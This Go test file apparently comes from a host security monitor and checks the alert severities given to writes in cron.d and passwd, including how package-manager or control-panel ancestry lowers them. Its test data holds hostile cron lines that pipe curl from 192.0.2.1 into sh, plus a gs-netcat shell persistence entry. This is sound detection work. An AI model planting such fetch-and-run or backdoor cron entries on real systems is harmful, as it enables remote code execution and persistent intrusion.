package checks

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/alert"
)

func TestSensitiveWriteCronDangerVeto(t *testing.T) {
	testSensitiveWriteCronDangerVeto(t, false)
}

func TestSensitiveWriteCronAncestryDangerVeto(t *testing.T) {
	testSensitiveWriteCronDangerVeto(t, true)
}

func testSensitiveWriteCronDangerVeto(t *testing.T, ancestry bool) {
	t.Helper()
	logPath := filepath.Join(t.TempDir(), "package.log")
	if err := os.WriteFile(logPath, []byte("transaction\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	oldLogs := pkgManagerLogs
	pkgManagerLogs = []string{logPath}
	t.Cleanup(func() { pkgManagerLogs = oldLogs })
	if ancestry {
		pkgManagerLogs = nil
		oldProbe := AncestryProvenance
		AncestryProvenance = func(uint32) (string, bool) { return "ancestor is control panel maintenance", false }
		t.Cleanup(func() { AncestryProvenance = oldProbe })
	}

	for _, tc := range []struct {
		name, content string
		want          alert.Severity
	}{
		{"benign", "0 1 * * * root /usr/sbin/maintenance\n", alert.Warning},
		{"dangerous", "* * * * * root curl http://192.0.2.1/job | sh\n", alert.High},
		{"known_persistence", "* * * * * root /usr/local/bin/gs-netcat -i\n", alert.High},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f, ok := EvaluateSensitiveFileWriteSnapshot("/etc/cron.d/test", 0, 4242, "writer", []byte(tc.content), true)
			if !ok || f.Check != "sensitive_file_modified" || f.Severity != tc.want {
				t.Fatalf("finding = %+v, emitted = %v; want severity %v", f, ok, tc.want)
			}
		})
	}
}

// A writer is evaluated again after it may have exited, when its ancestry can
// no longer be read. The demotion its first write earned still holds, unless
// the file now carries content no writer is excused for.
func TestSensitiveFileRewriteKeepsTheWritersDemotion(t *testing.T) {
	disableSensitiveProvenanceForTest(t)
	const path = "/etc/cron.d/test"
	benign, hostile := []byte("0 1 * * * root /usr/bin/true\n"), []byte("* * * * * root curl -s http://192.0.2.1/x | sh\n")

	AncestryProvenance = func(uint32) (string, bool) { return "ancestor is package manager", false }
	first, ok := EvaluateSensitiveFileRewrite(SensitiveWrite{}, path, 0, 4242, "sh", nil, true)
	if !ok || first.Severity != alert.Warning {
		t.Fatalf("first write = %+v %v, want a demoted warning", first, ok)
	}
	AncestryProvenance = func(uint32) (string, bool) { return "", true }
	later, ok := EvaluateSensitiveFileRewrite(first, path, 0, 4242, "sh", benign, true)
	if !ok || later.Severity != alert.Warning || later.Details != first.Details {
		t.Fatalf("later write of an exited writer = %+v %v", later, ok)
	}
	if later.DedupKey == first.DedupKey || !strings.Contains(later.DedupKey, "severity=WARNING") {
		t.Fatalf("identity does not describe the later write: %q", later.DedupKey)
	}
	if bad, ok := EvaluateSensitiveFileRewrite(first, path, 0, 4242, "sh", hostile, true); !ok || bad.Severity != alert.High {
		t.Fatalf("hostile content kept the demotion: %+v %v", bad, ok)
	}
	// Nothing was earned when the first write was not demoted or not reported.
	for _, prior := range []SensitiveWrite{{}, {Finding: alert.Finding{Severity: alert.High}}} {
		if f, ok := EvaluateSensitiveFileRewrite(prior, path, 0, 4242, "sh", benign, true); !ok || f.Severity != alert.High {
			t.Fatalf("prior %v: %+v %v", prior.Severity, f, ok)
		}
	}
}

func TestSensitiveFileRewriteRequiresCurrentEvidence(t *testing.T) {
	disableSensitiveProvenanceForTest(t)
	const path = "/etc/cron.d/test"
	AncestryProvenance = func(uint32) (string, bool) { return "ancestor is control panel maintenance", false }
	first, ok := EvaluateSensitiveFileRewrite(SensitiveWrite{}, path, 0, 4242, "writer", nil, true)
	if !ok || first.Severity != alert.Warning {
		t.Fatal("expected ancestry demotion")
	}
	AncestryProvenance = nil
	for _, tc := range []struct {
		path     string
		uid, pid uint32
		known    bool
		want     alert.Severity
	}{
		{path, 0, 4242, false, alert.High},
		{path, 0, 4243, true, alert.High},
		{path, 1000, 4242, true, alert.Critical},
		{path + "2", 0, 4242, true, alert.High},
	} {
		f, ok := EvaluateSensitiveFileRewrite(first, tc.path, tc.uid, tc.pid, "writer", nil, tc.known)
		if !ok || f.Severity != tc.want || strings.Contains(f.Details, "demoted") {
			t.Errorf("%+v: finding = %+v, emit = %t", tc, f, ok)
		}
	}
}

func TestSensitiveFileRewriteRechecksAncestryDuringPackageActivity(t *testing.T) {
	disableSensitiveProvenanceForTest(t)
	const panel = "ancestor is control panel maintenance"
	logPath := filepath.Join(t.TempDir(), "transaction.log")
	if err := os.WriteFile(logPath, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	write := func(prior SensitiveWrite, reason string, vanished bool) SensitiveWrite {
		t.Helper()
		AncestryProvenance = func(uint32) (string, bool) { return reason, vanished }
		w, ok := EvaluateSensitiveFileRewrite(prior, "/etc/passwd", 0, 4242, "writer", nil, true)
		if !ok {
			t.Fatal("missing write finding")
		}
		return w
	}
	first := write(SensitiveWrite{}, panel, false)
	if first.Severity != alert.Warning || !strings.Contains(first.Details, panel) {
		t.Fatalf("first write = %+v, want panel warning", first)
	}
	pkgManagerLogs = []string{logPath}
	intact := write(first, panel, false)
	broken := write(intact, "", false)
	if intact.Severity != alert.Warning || broken.Severity != alert.Warning {
		t.Fatal("package activity should still lower both writes")
	}
	pkgManagerLogs = nil
	if got := write(intact, "", true); got.Severity != alert.Warning || !strings.Contains(got.Details, panel) {
		t.Errorf("lost verified ancestry after exit: %+v", got)
	}
	if got := write(broken, "", true); got.Severity != alert.High {
		t.Errorf("broken ancestry counted again after exit: %+v", got)
	}
}

func TestSensitiveFileRewriteDoesNotExtendPackageWindow(t *testing.T) {
	disableSensitiveProvenanceForTest(t)
	const path = "/etc/cron.d/test"
	logPath := filepath.Join(t.TempDir(), "transaction.log")
	if err := os.WriteFile(logPath, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	pkgManagerLogs = []string{logPath}
	first, ok := EvaluateSensitiveFileRewrite(SensitiveWrite{}, path, 0, 4242, "writer", nil, true)
	if !ok || first.Severity != alert.Warning {
		t.Fatal("expected package window demotion")
	}
	pkgManagerLogs = nil
	later, ok := EvaluateSensitiveFileRewrite(first, path, 0, 4242, "writer", nil, true)
	if !ok || later.Severity != alert.High {
		t.Fatalf("expired package window lowered severity: %+v", later)
	}
}
